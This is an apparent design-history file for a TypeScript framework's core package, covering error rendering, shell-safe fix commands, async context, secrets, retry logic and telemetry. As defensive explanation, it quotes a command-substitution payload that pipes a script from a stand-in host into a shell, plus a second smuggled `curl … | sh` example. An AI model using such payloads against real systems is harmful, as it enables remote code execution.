# @ultimat3/core — history

The reasoning moved out of [`packages/core/CLAUDE.md`](../../packages/core/CLAUDE.md) (plan 101,
slice 17 f, `As of 2026-09-23`), verbatim and under its original headings. A record of why, never
a current fact: the rules that still hold are in that file, and where the two disagree it wins.

## @ultimat3/core — agent notes

Tier 0. **Imports no `@ultimat3/*` package.** Everything else depends on this, so a change here
is a change to every package.

| Rule | |
|---|---|
| Deps | none (`bun-types` only) |
| Errors | subclass `UltimateError`; never `throw new Error` |
| Values in a message | `renderCauseValue()` / `renderFixLiteral()`; never raw `JSON.stringify`, `String()` or `${…}` on an `unknown` |
| A value in a `fix:` a shell READS | `renderFixShellArg(value, placeholder)` — `renderFixLiteral` answers DOUBLE quotes, in which `$(…)`, `` ` `` and `${…}` are still live, so it is the wrong tool for a command position and cannot be made right. An ordinary path or URL passes through; anything a shell would read becomes the placeholder. Reproduced: an unauthenticated `GET /$(curl -s http://evil.sh\|sh)` rendered that substitution into `x g route …`, the line the framework tells its reader to paste |
| Whether that value TRAVELS | `isFixShellSafe(value)` — the predicate `renderFixShellArg` is itself built on, never a second copy of the rule. A placeholder is honest text and it is NOT a runnable command: `curl -sS -m 5 <the provider jwks_uri>` is read by a shell as a redirection from a file called `the`, and `rm -f <the profile directory>/SingletonLock` deletes nothing it names. A `fix:` whose value sits mid-command asks this first and emits PROSE when the answer is no — `@ultimat3/auth`'s `jwks.ts` and `@ultimat3/scraping`'s `profileLocked` are the worked examples |
| Rendering the 3-line format | nothing to remember — `UltimateError`'s CONSTRUCTOR escapes `code`, `title`, `cause`, `fix` and `docs` with `singleLine()`. Call it yourself only when you render a shape this class never built, e.g. a `Finding` |
| A value a CALLER supplied | `describeValue()` — shape, never content. `renderCauseValue` is safe against throwing, not against leaking |
| Reading a caught value | `renderThrowable()` / `isThrownError()` / `stringField()`; never `error.message`, `error instanceof Error` or `typeof error.code === 'string'` directly — the probe throws before the renderer runs |
| New code | add to `CORE_CODE_TITLES` in `core-error-codes.ts` — a side-effect anchor the barrel bare-imports, so `UltimateError` alone (2,353 B, from 5,265 B) never carries the table; an untitled code renders humanised |
| Where an error points | `ERROR_DOCS_URL` — one constant, never a per-code URL. `docs:` is omitted at every construction site and resolved from the registry |
| Time | take a `Clock`; `Date.now()` / `new Date()` only inside `clock.ts` |
| Context | never thread `ctx` as a parameter — `useContext()` |
| A value ambient across an `await` | `asyncContext<T>(subject)` from `async-context.ts`, in **every** package — never `new AsyncLocalStorage` |
| Exports | add to `src/index.ts` explicitly; no `export *`. ONE subpath, `@ultimat3/core/page` (`src/page.ts`): the page handle, the principal fence and the page's shared names, re-exported by the barrel too — a browser module imports them there because any barrel import retains the error registry (~7.6 kB) through the anchored `schema-error-codes.ts`. `page-bundle.test.ts` pins the retained module set and the 1.5 kB ceiling; nothing that constructs an error may join it. Three subjects that each span a dozen modules arrive through `src/exports/` — every name is still written out in `index.ts`, so the public surface is one file to read |
| Files | < 200 LOC, 500 hard ceiling, one responsibility, `kebab-case.ts`, test beside source |
| Type claims | `type-pins.ts`, never a `.test.ts` — `tsconfig.json` excludes tests, so `tsc` never reads one |

Deliberate cycles (safe — nothing is referenced at module-evaluation time):
`errors.ts ⇄ error-codes.ts`. Keep it that way: no top-level `UltimateError` use in
`error-codes.ts`.

**`async-context.ts` is the framework's ONE `AsyncLocalStorage`, and that is a framework rule
rather than a core one, `As of 2026-08-20`.** `asyncContext` is exported from `src/index.ts` and
six modules outside this package opened their own before they adopted it — `@ultimat3/db`'s
transaction, statement attribution and expected-loop scopes, `@ultimat3/entity`'s `crossTenant`,
`@ultimat3/ai`'s budget ledger and LLM stream sink. Each was a module-scope `new` a browser bundler
turns into `TypeError: undefined is not a constructor` at module EVALUATION, so importing any of
those packages from a client bundle failed before a line of app code ran. Reads degrade to
`undefined`, writes throw `X_ASYNC_CONTEXT_UNAVAILABLE`; deferring the construction changes nothing
a server can observe — the storage is built on the first `get()` or `run()` rather than at module
evaluation, and `getStore()` outside a scope answers `undefined` either way.

The mechanical half is `scripts/async-context-guard.ts`, collected by `x verify`'s `unit` step
through `scripts/async-context-guard.test.ts` — it refuses a `new AsyncLocalStorage` **and** the
import that binds the class, aliased or namespaced, anywhere but this one file. The browser-barrel
test in `async-context.test.ts` covers the same defect for core alone and cannot see another
package; the guard cannot see a runtime `await import('node:async_hooks')`. Neither is the other's
duplicate.

`error-render.ts` imports nothing, including from this package — an error factory that dies
formatting its own message is the failure it exists to prevent, so it cannot depend on anything
that could itself throw. The same defect shipped three times (`entity`, `flags`, `cli`) before
this file existed; `renderCauseValue` is `@ultimat3/entity`'s `renderValue` moved down a tier
VERBATIM, `a object` included, so a package adopting it changes no message. `toUltimateError`,
`parseId` and `readPackageVersion` are its first callers. The mechanical half is
`scripts/error-render.ts` on `x verify`'s `errors` step (`X_ERROR_RENDER_UNSAFE`) — it reads
parameters typed `unknown` that reach a `cause:` / `fix:`, and it cannot see a value laundered
through a local helper first (`packages/ui/src/components/ErrorState.tsx` builds a `message`
const, then assigns it).

`singleLine` is the escape that keeps the 3-line contract to three lines, and it exists because
`scripts/error-render.ts` **cannot see this class**. That gate refuses a parameter typed
`unknown`/`any` reaching a `cause:`; a value that is already a `string` renders without throwing, so
there is nothing for it to object to — while a newline in one adds a line to a format that is
line-oriented in the terminal, in CI logs and inside the dev overlay's `<pre>`. Three holes shipped
in `@ultimat3/auth` under a green check, the worst reachable by an unauthenticated stranger with one
crafted OIDC token (issue #97).

**It is applied in the CONSTRUCTOR, `As of 2026-08-20` — not at the renderers, which is where it
went first and could not stay.** Escaping at each renderer was six call sites, and six is a number
that only goes up: a seventh in this repo, and every renderer an APP writes, would each have had to
remember. `format()` is also not the only reader — an uncaught throw prints `.message`, a log line
takes `.cause`, `--json` takes `toJSON()` — so a per-renderer escape left three of four doors open.
One constructor covers all of them, and `singleLine` is idempotent, so a call site that already
escaped (`@ultimat3/auth` renders `claims.iss` at its source, quotes and all) is unharmed. `format()`
therefore interpolates the fields bare: a second pass would be a second place that has to be right.
The four renderers that still call it — `renderErrorLines` in `@ultimat3/http`,
`renderFrameworkError` in `@ultimat3/mcp`, `renderFinding` / `detailLines` in `@ultimat3/cli` — take
shapes this class never built (a `Finding`, a catalog entry), which is the one case left.

It is not a general sanitiser: a cause is prose and keeps its quotes,
its backslashes and its percent signs — only the control range is touched. Line breaks are the
structural half; the rest of C0 and DEL ride along because a terminal reads a raw `\u001b` as an ANSI
escape, so a cause could repaint the screen or hide the line above it. `@ultimat3/schema` carries a
deliberate duplicate — `schema -> core` stays forbidden, so that direction cannot be collapsed —
pinned behaviourally by `single-line-pin.test.ts`, which lives HERE `As of 2026-08-27`, at the tier
the invariant belongs to, and pins `ERROR_DOCS_URL` and the brand key beside it.

**`core -> schema` is a declared edge `As of 2026-08-27`, and FIVE copies went with it.**
`describeValue`, `charCount`, `CURRENCY_CODE_PATTERN`, `SCHEMA_ERROR_CODES` and `isIanaZoneName`
were all restated here because both packages are tier 0 and neither could import the other; they
were held equal by 394 lines of pin test in `@ultimat3/cli`, a TIER-5 package pinning a tier-0
invariant that no rule required to exist. `describeValue` is the one that made it urgent — it
prints INSTEAD of a rejected password, so the safety property of the framework's most
security-sensitive renderer rested on a 63-line behavioural pin at tier 5. `error-render.ts`
re-exports schema's now, and the four pin files are deleted.

The edge cost was MEASURED before it was declared, because axiom 6 makes it a measurement and not
an argument — `docs/architecture/01-package-map.md` carries the table. Short version: the edge
alone TRIPLED a core-only browser chunk (6,362 → 19,018 B), because importing schema's barrel with
no `sideEffects` field forces a bundler to keep every module it reaches; `@ultimat3/schema` now
declares `sideEffects: false`, which `bun run side-effects` had already measured as true of it, and
the cost drops to ~1 kB — while `moneyText` from `@ultimat3/ui`, which always carried schema, comes
out 7.8 kB SMALLER.

**A string's length is CODE POINTS, `As of 2026-08-22`**
— `validators.ts` rejects in that unit and `json-schema.ts` publishes `minLength` in it, so
`.length` made `t.string.min(3).safeParse('👍a')` say "at least 3 chars, received a string of 3
characters". The rule it enforces: a `cause` reaches the log index AND the
HTTP problem document, redaction is by log FIELD key, and a value baked into a message string has
no key left to redact — so `parseId`/`uuidTimestamp` describe a rejected id and never echo it.

`logger.ts` must not import `context.ts`. `context.ts` injects the ids via
`setLoggerContextFields()`. It **does** import `secret.ts`, one way only: `secret.ts` owns
`REDACTED` so a `Secret` can render it without importing the logger, and `logger.ts` re-exports
the constant so there is still one definition and one public path.

`ActorFacts` is the app's extension point on `Actor` — module augmentation, the same trick as
`CtxServices` and `PermissionRegistry`. Core declares the seam and **never a fact**: augmenting
`ActorFacts` inside the framework would declare that fact for every app. Every fact reads as
`T | undefined` through `actorFact()` on purpose — an unresolved fact must deny, and a job, a
test and an MCP token exchange all mint actors that resolved nothing. `type-pins.ts` pins that
shape against a locally declared sample interface for exactly that reason.

| Concept | Owner | Note |
|---|---|---|
| which deploy this is | `environment.ts` (`ULTIMATE_ENV`) | the twin of `ROLE`; never declare a second env var for it |
| what this process does | `roles.ts` (`ROLE`) | |
| how a route renders, caches offline and hydrates | `route-vocabulary.ts` (`RENDER_MODES`, `OFFLINE_STRATEGIES`, `HYDRATE_STRATEGIES`) | tier 0 because SIX packages name them and imports only go down — `render`, `http`, `seo`, `manifest` and `pwa` each kept a hand-copy until 2026-08, and `'spa'` was deleted from one while five went on admitting it under a green typecheck. Every union is `(typeof ARRAY)[number]`, pinned in `type-pins.ts`; `scripts/render-modes.test.ts` refuses a second declaration anywhere in `packages/*/src`. Re-export it, never restate it |
| which rungs a cache ladder has | `cache-vocabulary.ts` (`CACHE_TIERS`) | tier 0 for the same reason, one tier lower down the stack: `app.config.ts` picks tiers by name and `@ultimat3/cache` builds them by name, and until 2026-08-22 those were two different vocabularies — config accepted `memo \| lru \| shared \| isr \| cdn`, the ladder ordered `request-memo \| lru \| redis \| cdn`, nothing mapped one onto the other, and `cache: { tiers: ['isr'] }` typechecked and selected nothing (issue #293). `TIER_ORDER` IS this array, so read order and the config vocabulary cannot disagree. `isr` is a `RenderMode`, never a tier. Pinned in `type-pins.ts` and by `scripts/render-modes.ts` |
| which build of the APP this is | `app-version.ts` (`APP_VERSION`) | one reader, `dev` by default: `db` writes it into `x_migrations` and `jobs` into `x_backfills`, and `jobs` cannot reach `db` for the answer |
| the values | `env.ts` | `checkEnv().values` holds REAL secrets — anything that prints goes through `maskedEnvValues()` |
| `.env.example` | `env-example.ts` | a projection of the schema, never hand-maintained |
| loading `.env` | **Bun**, not us | `envFileCandidates()` documents the measured order; there is no `.env.staging` |
| how long to wait, and whether to wait at all | `backoff.ts` + `retry.ts` | one curve and one executor; `jitter` is REQUIRED on a retry policy and defaults to `none` on the arithmetic |
| N callers on one key | `single-flight.ts` | identity-checked eviction, optional injected deadline; `@ultimat3/cache`'s is this shape |
| how many at once | `flight-gate.ts` | hand-over on release, refusal past `maxQueued`, injectable `overflow:` refusal |
| whether an answer still applies | `generation-fence.ts` | `X_SUPERSEDED` / `isSuperseded`; nothing else in the tree had one |
| which HTTP statuses are worth repeating | `retryable-status.ts` | `>= 500` plus 408, 409, 425, 429 — the two byte-identical copies' set |
| how long this request has left | `request-budget.ts` (`Ctx.deadlineAt`, `REQUEST_TIMEOUT_HEADER`) | `@ultimat3/http`'s `startDeadline` is the one production writer of the instant; `traceHeaders()` is the one writer of the header. It lives here because the READER is tier 2 and the WRITER is a typed client in tier 0, and a second literal for the header name is a propagation that stops working the day either string is edited. A spent budget sends nothing rather than `0` — the far side ignores anything under 1ms and falls back to its own, which is the failure the header exists to prevent, one hop later |
| the five above, composed into one typed-client call | `client-flight.ts` + `client-wire.ts` | `@ultimat3/action` and `@ultimat3/query` both project a typed client and are both tier 3, so neither could import the other: it shipped as a byte-identical 288-line + 85-line copy in each, policed by a `client-twin.test.ts` in both. Both packages re-export these names, so their public surface is unchanged. Declares NO code of its own — `X_SUPERSEDED`, `X_TIMEOUT` and `X_FLIGHT_GATE_OVERLOADED` are already here |
| the browser's one HTTP function, its records envelope, the per-tab handle and the principal fence | `client-transport.ts`, `client-dispatch.ts`, `client-problem.ts`, `client-paths.ts`, `record-envelope.ts`, `record-sink.ts`, `client-scope.ts` | plan 101, 21.0.0. `pageClient()` is the ONE `globalThis` write (`Symbol.for('ultimate.client')`) — a module-scope singleton would be one store per island bundle, which `record-sink.test.ts` reproduces by importing the module twice. The scope's listeners live ON the handle for the same reason. `clientTransport` must never value-import `createClientFlight` or `traceHeaders()` (sizes in its header). `isSuperseded` answers both `X_SUPERSEDED` and `X_CLIENT_SCOPE_CHANGED` — one reader, never a second predicate. The fence does NOT `bump()` a caller's flight: a flight's fence refuses writes too, and a write across a rescope must resolve. A write never dedupes, idempotency key or not; a read dedupes only with a caller's `flight` — there is no default flight, decided 2026-09-22. Trace and budget headers reach the transport through an OUTBOUND SLOT on the page handle that `runWithContext` and `startSpan` fill (`outbound-headers.ts`) — never a `traceHeaders()` call in a client: that put 12.9 kB of telemetry/context/logger into every island for a header a browser never has. Measured browser-minified through the barrel, As of 2026-09-22, before → after the slot: `clientTransport` 13,328 → 13,571 B, `pageClient` 7,964 → 8,139 B; re-measured As of 2026-09-23 (one entry importing `packages/core/src/index.ts` by path): 14,405 B and 8,853 B. `rpc`'s figures live in ONE table, [`packages/action/CLAUDE.md`](../../packages/action/CLAUDE.md) (the `ClientFlight` bullet), and `queryClient`'s in [`packages/query/CLAUDE.md`](../../packages/query/CLAUDE.md) — never restated here. The floor under all of them is the error-code registry (~7.6 kB) the anchored `schema-error-codes.ts` pulls into ANY barrel import; `pageClient` from its own module is 332 B. `pageClient()` reads its initial principal from `<meta name="ultimate-scope">` (`CLIENT_SCOPE_META`, which `@ultimat3/render` imports) once, at creation — THREE states: content = that principal, empty = `null` (anonymous), no tag or no `document` = `undefined` (UNSCOPED: a page rendered for nobody; nothing is persisted under it) |
| a write's public name | `write-digest.ts` (`writeDigest`, `isWriteDigest`, on `./page` too) + `write-origin.ts` (`withWriteOrigin`, `currentWriteOrigin`, `WRITE_ORIGIN_WAL_PREFIX`, server-only) | the SHA-256 of an idempotency key, 32 hex. `@ultimat3/action`'s HTTP projection opens the scope, `@ultimat3/entity` carries it onto a row change and into the WAL, `@ultimat3/realtime` stamps it on a `records` frame and the page matches its own. Tier 0 because all four read it and none may import another. A malformed value runs the work unnamed: the scope is a label, never a gate |
| which row survives a conflict | `conflict-policy.ts` (`ConflictPolicy`, `resolveConflict`, `Row`) | the one vocabulary `action`'s mutator and `realtime`'s rebase both read |
| the four shapes of an async region | `async-state.ts` (`AsyncState`) | moved from `@ultimat3/ui`; tier 0 so `realtime` can return it and `ui` can render it |
| is this `unknown` a keyed record? | `json-object.ts` | `isJsonObject`, which was the same three terms in both those packages' `stable.ts`. A `Date` and a class instance PASS: it narrows a shape, it does not certify provenance |
| a value that must not be printed | `secret.ts` | redacted by VALUE; `revealSecret()` is the one way out, on purpose greppable |
| an `Intl` formatter cache, and the screen in front of it | `intl-cache.ts` (`cachedFormatter`, `canonicalLocale`, `assertLocale`, `MAX_CACHED_FORMATTERS`, `MAX_LOCALE_EXCERPT`) | a locale and a zone arrive from a request header, so the tag must be REFUSED when it is not a tag (`X_LOCALE_INVALID`), the key must be canonical AND the cache bounded — never a second copy of any of the three. The refusal is bounded too: the `cause` quotes back at most `MAX_LOCALE_EXCERPT` (35, RFC 5646 §4.4.1) code points and says so when it cut, and the whole tag rides in `meta.locale` — a `cause` reaches the 400 body and the log line, where a value with no key has nothing a redactor can address |
| the text direction of a locale | `locale-direction.ts` (`directionOf`, `isRtl`, `Direction`) | a script fact, moved here from `@ultimat3/i18n` (which re-exports it) on 2026-09-19: `@ultimat3/ui`'s provider reflects `dir` onto `<html>` from the locale it was handed, and reaching the i18n barrel for that one function put the framework catalog it installs at import into every browser chunk with a `UiProvider` (issue #490) |
| the committed encrypted values | `secrets.ts` (envelope) + `secrets-store.ts` (files, `installSecrets`) | plaintext is a flat map of ENV NAMES; there is no `secrets.get()` |

`installSecrets()` is the ONLY path from `secrets.enc.json` to an app value, and it lands in
`process.env` before `defineEnv` reads it — so a secret has one declaration (`envSchema`), one
`.env.example` row, one mask and one reader. A second accessor would be five second
implementations. The real environment always wins, which is what lets one image run in Compose and
on K8s off one committed file.

`intl-cache.ts` is tier 0 because two tier-1 packages need it and tier 1 may not import sideways.
It was `@ultimat3/time`'s, internal, until 2.0.0, when `@ultimat3/money`'s `formatMoney` was found
keyed raw on the caller's locale into an unbounded `Map` — 20,000 valid `en-US-x-*` tags from one
`Accept-Language` header retained +55.1 MB of RSS (measured `As of 2026-08`). Copying the FIFO into
`money` would have been a second answer to one question (axiom 1); `money → time` is a sideways
import `bun run boundaries` refuses. The bound and the canonical key are **two halves of one rule**
and live in one file for that reason: a canonical key bounds nothing (an unknown `-u-` extension
value survives canonicalization as a distinct string) and the cap alone lets one locale evict
itself under three spellings. Never build an `Intl` formatter on a caller string without both.

`assertLocale` and `X_LOCALE_INVALID` moved here from `@ultimat3/time` in 16.x, for the third
time the same argument was made: `@ultimat3/money` handed a malformed `Accept-Language` tag
straight to `Intl.NumberFormat` at four entry points and let a bare `RangeError` out, and copying
time's screen down would have been a second answer to one question. Validating and keying are ONE
step — `getCanonicalLocales` runs exactly the check `supportedLocalesOf` throws on and hands back
the spelling the cache keys on — which is why the screen lives in this file and not beside it. A
code has one declaration: `X_LOCALE_INVALID` left `TIME_ERROR_CODES` in the same change, or
`registerErrorCodes` would raise `X_ERROR_CODE_DUPLICATE` the moment both packages loaded.

`secrets-errors.ts`'s four command lines are screened, `As of 2026-09-06`: `x secrets` takes the
app root, so `at` and `keyPath` are `join(root, …)` — data — and three of them lead with
`git checkout --` while `X_SECRETS_KEY_MISSING` puts a path INSIDE a `$(cat …)`, where a second
`$(…)` substitutes before `cat` runs. The path goes through `renderFixShellArg`; the variable name
is matched against `/^[A-Z_][A-Z0-9_]*$/` and a non-name degrades the whole line to prose, because
`export PATH; curl … | sh=` has no quoted form that makes it an assignment. `X_SECRETS_KEY_MISMATCH`
carries no key id in its command at all: the id is read out of the envelope of a file on disk, so a
newline in it ends the trailing `#` comment and appends a second command — the `cause` and `meta`
name it, and the `fix:` points at the cause.

`secrets-errors.ts` registers its seven codes through `registerErrorCodes()` rather than joining
`CORE_CODE_TITLES` — the codes and the module that throws them ship together, and `registerErrorCodes`
is the one mechanism that raises `X_ERROR_CODE_DUPLICATE` if anything else claims one. Consequence
to know: a test that calls `resetErrorCodes()` drops these titles like any other package's, so take
`errorCodeSnapshot()` first. The envelope carries a `kid` (a domain-separated, truncated SHA-256 of
the master key) purely so *wrong key* and *edited file* are two codes and not one shrug — GCM alone
cannot tell them apart.

`schema-error-codes.ts` is the same shape a second time, for codes this package does not even own.
`@ultimat3/schema` is tier 0 like `core` and cannot call `registerErrorCodes()` itself — that would
be `schema -> core`, which stays forbidden. So core READS `SCHEMA_ERROR_CODES` over the declared
edge and registers it unconditionally at import time, and any process that imports core (not just
`@ultimat3/cli`, which used to be the only registrant) renders schema's real titles. The retry
classification is derived from the same set rather than typed out beside it: a fifth code would
have been silently absent from a hand-written list, and an unregistered code reads as UNCLASSIFIED,
so a schema refusal inside a job body burns the whole retry policy re-proving an answer no attempt
can change.

`timing-safe-equal.ts` holds the one constant-time string comparison `@ultimat3/auth` and
`@ultimat3/storage` both need — core is the lowest tier both can reach, so the shared code lives
here rather than in either package copying the other's file.

`canonical-json.ts` is the same shape for the hash every SHARING key in the framework is taken
over, `As of 2026-08`. `canonicalJson` is an INJECTIVE canonical form and `fingerprint` is
SHA-256/16 of it, and three tier-3 packages needed exactly this while none may import another:
`@ultimat3/action`'s `requestHash` and job dedupe key, `@ultimat3/query`'s `queryHash` (a
read-cache entry, a cursor scope, a live query id) and `@ultimat3/realtime`'s `qid`. Each kept its
own copy and the copies had **diverged in a way that leaked**: query's had no `Date` branch, so
`Object.keys(date)` was `[]`, every date rendered `{}`, and one cache key, one cursor scope and one
live window answered for every date window of a read — reachable straight off a query string, since
`coerceQuery` turns a `t.date` member into a real `Date`. Injective is the whole requirement, not a
formatting preference: every one of those keys decides which of two callers is served the other's
answer. So `NaN`, `±Infinity` and `-0` are bare tokens the quoting `string` branch cannot spell,
and a `Date`, a `Map` and a `Set` — the three values with no own enumerable key — are TAGGED. Never
add a fourth copy, and never make it parseable: `@ultimat3/action`'s `stableStringify` is the
DOCUMENT form for that (it publishes `openapi.json`), and it is a different function on purpose.

`decimal-order.ts` is the third instance of the same rule, over a value rather than a shape.
`compareDecimalText` is the exact ordering of two decimals however long the digits run — the order
Postgres gives a `numeric` or an `int8` over the TEXT `@ultimat3/entity`'s `bigint()` and
`decimal()` hand back, where `String(left) < String(right)` answers `["10","100","2","9"]` for
`["2","9","10","100"]` and cuts a keyset page where the database does not. It answers **`undefined`**
when either side is not a plain decimal, and that is the contract, not a convenience: a caller that
knows the column's declared kind asks (`@ultimat3/entity`'s `compareByKind`), and a caller that does
NOT — `@ultimat3/query`, whose `OrderKey` is a name and a direction — must never, because Postgres
orders a `text` column of digits lexically and a comparator guessing would trade one disagreement
with the SQL it printed for another.

`format-bytes.ts` is the same rule at its smallest, `As of 2026-08-22`: one `formatBytes(bytes)`,
1024-base, `b|kb|mb|gb`, for the byte count an error message carries. `@ultimat3/render` (t4) and
`@ultimat3/pwa` (t4) each had one and they had diverged — render's stopped at `kb`, so a 5 MiB route
read `5120kb` in `X_BUDGET_EXCEEDED` and `5mb` in the precache warning about the same bytes, and
`@ultimat3/cli`'s budget error imported render's. Deliberately NOT
`@ultimat3/ui`'s `formatBytes(bytes, locale)`, which is a different function and stays: that one is
`Intl`-formatted and DECIMAL (kB = 1000 B, which is what `Intl`'s unit means), for a human reading a
file picker, where this one must line up with a bundler's own KiB figures and must not move with the
reader's locale. **Not mechanised** — no gate refuses a third copy, unlike `render-modes.ts` for the
route vocabulary; a `formatBytes` reappearing in `packages/*/src` is caught by review only.

The **flight layer** is the same rule over control flow rather than over a value, `As of
2026-08-23`: `backoff.ts`, `retry.ts`, `single-flight.ts`, `flight-gate.ts`, `generation-fence.ts`
and `retryable-status.ts` — plus `client-flight.ts` and `client-wire.ts`, which compose them into
one typed-client call and arrived the same way the layer itself did, as two identical copies in two
packages that may not import each other. Measured before it existed — FOUR backoff curves
(`@ultimat3/jobs` equal-jitter, `@ultimat3/ai` full-jitter with `Math.random` inline and therefore
untestable, `@ultimat3/realtime` 0-based-attempt full-jitter, `@ultimat3/db` none at all), FIVE
retryability tables of which `packages/cache/src/purge-http.ts:19` and
`packages/mail/src/driver-resend.ts:27` were byte-identical in two packages that cannot import
each other, FOUR bounded pools and FOUR dedupers. `error-retry.ts` had declared the vocabulary and
**nothing consulted it before retrying**; `retry()` is the executor it never had, and
`classifyThrown` / `statedDelayMs` moved down here beside the table they read (`@ultimat3/jobs`'
`retry-classification.ts` is that pair one tier up and can delegate to it unchanged). Nothing in
the layer imports anything but this package, nothing runs at import time, and every source of
non-determinism — the roll, the sleep, the clock, the timer — is injected, because a schedule
provable only by waiting is a schedule no test pins.

**`backoffDelay` REFUSES a non-finite bound, `As of 2026-08-26`, and that is a behaviour change.**
It used to answer `0`, on the argument that 0 is "wrong loudly". It is not: measured,
`retry({ attempts: 5, max: NaN })` slept `[0, 0, 0, 0]` and `factor: NaN` slept `[1000, 0, 0, 0]` —
a retry loop with no wait at all, which is the failure backoff exists to prevent, on the tree's ONE
curve (`bun run flight-copies`), reaching every retry in the framework. `attempt`, `base`, `max`
and `factor` each go through `finiteOption` before the clamps, because `Math.max`, `Math.min` and
`Math.trunc` propagate rather than validate and `Math.min(raw, Infinity)` is `Infinity`. The
`return 0` below them stays and is still reachable, by exactly one route: `factor ** (step - 1)`
overflows around attempt 1030 and `0 * Infinity` is `NaN` — a zero base is a caller asking for no
wait, which is the answer it gets.

**`finiteOption` / `finiteCount` (`finite-option.ts`) are the framework's ONE screen for a numeric
option, `As of 2026-08-26`.** They landed here because `@ultimat3/jobs`, `@ultimat3/realtime` and
`@ultimat3/query` each held a byte-identical copy; all three were deleted and now import these.
`finiteCount(subject, option, value, min)` takes `min: 0 | 1` as a DEFAULT PARAMETER rather than
shipping a third `finitePositive`, because only the caller knows what zero means —
`requestTimeoutMs: 0` is "no deadline", a pool `max: 0` is a pool nothing can run on.
`bun run finite-bounds` is the ratchet, and it recognises a repair by the SHAPE OF THE CALL: a
package screen that does not carry `Finite` in its name is invisible to it, which is why
`assertFiniteImageQuality`, `assertFiniteOtlpBound` and their siblings in five other packages are
spelled that way.

Two rules that are not preferences. `backoffDelay` clamps to `max` **before** jitter: capping after
turns `full` into a distribution whose upper half is a single value at `max`, which is the
correlation jitter exists to remove. `createFlightGate` **hands** its slot to a waiter rather than
releasing it: decrementing first lets a caller arriving in the same tick past the ceiling while the
waiter's continuation is still a queued microtask — `@ultimat3/auth`'s `createKdfGate` states the
same rule, and `overflow:` is the seam that lets it keep throwing its own `X_OVERLOADED` while
delegating the mechanism. `X_FLIGHT_GATE_OVERLOADED` is core's own code and not auth's borrowed
one: `X_OVERLOADED` belongs to `@ultimat3/http` (tier 2), and tier 0 may not borrow upward.

**`client-flight.ts` INVERTS `retryDecision`'s unclassified default, and that inversion is the
point of it having a `transient:` parameter at all.** `retry.ts` sends a throw nobody classified
again until the attempts run out, which is right for a job and wrong for a client: `fetch` rejects
with a bare `TypeError` for a dead network and a `DOMException` named `AbortError` for the caller's
own cancellation, and nothing can tell them apart from the class alone — so inheriting the default
retries a caller's own abort. `@ultimat3/ai` and `@ultimat3/db` each declined the executor outright
over it; this is the third refusal, and the one that keeps the executor by supplying a predicate.
Never "simplify" it back to the default.

**`ClientFlight` must stay `import type`-only in both packages' `client.ts`, and that erasure is
the whole tree-shaking story.** `import { rpc } from '@ultimat3/action'` is 14,759 B minified for
the browser and 20,292 B with `createClientFlight` beside it; `queryClient` is 12,755 B against
17,912 B. A value import from `client.ts` would put `retry.ts`, `single-flight.ts`,
`generation-fence.ts`, `flight-gate.ts` and `backoff.ts` into every caller's chunk. Measure through
the PUBLIC specifier — `Bun.build`, `target: 'browser'`, `minify: true` — and expect ±376 B run to
run: `Bun.build` 1.4.0 drops this package's `schema-error-codes.ts` from some builds even though
`sideEffects` names it (issue #273), which is exactly the size of the schema error titles.

`mcp-exposure.ts` is the same shape for a declaration rather than an algorithm: `isMcpExposed` is
the ONE answer to "did this primitive opt into being an MCP tool?", asked by `action`, `query`
(t3), `mcp`, `ai`, `manifest` (t4) — five packages that cannot import each other, so core is the
only tier all of them reach. Three spellings of the same question shipped before it (`=== true`,
`!== false`, `?? true`), which published tools in `openapi.json` and `x.manifest.json` that no
surface would serve. Never add a second reader: `@ultimat3/cli`'s `mcp-exposure-pin.test.ts` is
what makes "one predicate" checkable, since no single package below tier 5 can. The one deliberate
exception is `@ultimat3/admin`'s own catalog, which is opt-OUT and says why in `mcp-tools.ts`.

Metrics mirror tracing exactly — `metrics.ts` is to `telemetry.ts` what a counter is to a span:
always on, no-op exporter by default, driver on the wire. `runtime-metrics.ts` is the only place
that names a series the deploy chart reads (`http_requests_total`, `connections`, `queue_depth`);
`SCALING_METRICS` keys them by `ScalingSignal` so `roles.ts` and `docker/helm` cannot drift.
Core declares the instruments and never calls them for another package's events. `As of 2026-08`
the recorders are wired, and there is exactly one call site per package — a second one anywhere is
the bug:

| Recorder | The one caller | Why that seam |
|---|---|---|
| `recordRequest` | `@ultimat3/http` `pipeline.ts`, the `finally` around `execute` | every request passes it once, error paths included |
| `recordConnection` | `@ultimat3/realtime` `socket.ts`, `SocketRegistry.add`/`remove` | the only definition of a live connection; close, idle sweep and drain all pass through it, so the gauge cannot leak |
| `recordQueueDepth` | `@ultimat3/jobs` `worker.ts`, throttled inside `tick()` | the worker is the only process that reads its own queue |
| `recordJob` | `@ultimat3/jobs` `worker.ts`, the outcome branch inside `tick()` | the loop is where the queue name is in scope; `JOB_OUTCOME_LABELS` maps the four outcomes onto three labels and drops `suspended`, because parking a run is control flow |
| `recordLeaseLost` | `@ultimat3/jobs` `heartbeat.ts`, once per lease that lapsed | the lease heartbeat is the only thing that knows a renewal stopped landing; deliberately not an `outcome` on `jobs_total`, because nothing failed and nothing finished — the queue simply re-delivered a job this process was still running |

Tracing has three parts and they are three files on purpose: `telemetry.ts` builds spans,
`sampler.ts` decides whether a trace is worth exporting, and `otlp*.ts` puts it on the wire.
`span.end()` returns early when `traceFlags & 1` is 0 — the bit is obeyed, not merely forwarded,
which is what stops an exporter from turning 40k rps into 40k rps of spans. `configureTelemetry`
takes a `Sampler`; the default reads `OTEL_TRACES_SAMPLER*` **at the first span, never at module
scope** (same call-time rule as `cursor.ts`'s secret). `resetTelemetry()` drops both.

**An empty `spanId` means "no inbound decision", and every reader must honour it, `As of
2026-08-22`.** `currentSpanContext()` synthesises `{ traceId, spanId: '', traceFlags: 1 }` from the
request context — a trace id this process minted, plus the header it would send onward. Handing
that to `Sampler.shouldSample` as a parent made `parentBasedRatioSampler` inherit a bit nobody sent,
so at ratio 0 a root span outside a request exported 0 and one inside exported 1 — and
`@ultimat3/http`'s `pipeline.ts` is `runWithContext` then `withSpan`, so **every HTTP root span was
exported at every ratio**. `startSpan` now narrows through `inboundParent()`: the trace id is
carried, the decision is not. It is the same discriminator `end()` already used to drop a synthetic
`parentSpanId`.

The OTLP exporters are built, not wrapped, and the case is in
[`docs/idea/18-build-vs-wrap.md`](../../docs/idea/18-build-vs-wrap.md): OTLP/HTTP JSON is `fetch`
plus `JSON.stringify`, while `@opentelemetry/api` would put a SECOND `Span` type in the framework
(axiom 1) and `sdk-node` would fight `context.ts` for the AsyncLocalStorage. `otlpTraceRequest` /
`otlpMetricsRequest` are pure so the wire format is a unit test, exactly as `sentryEnvelope` is.
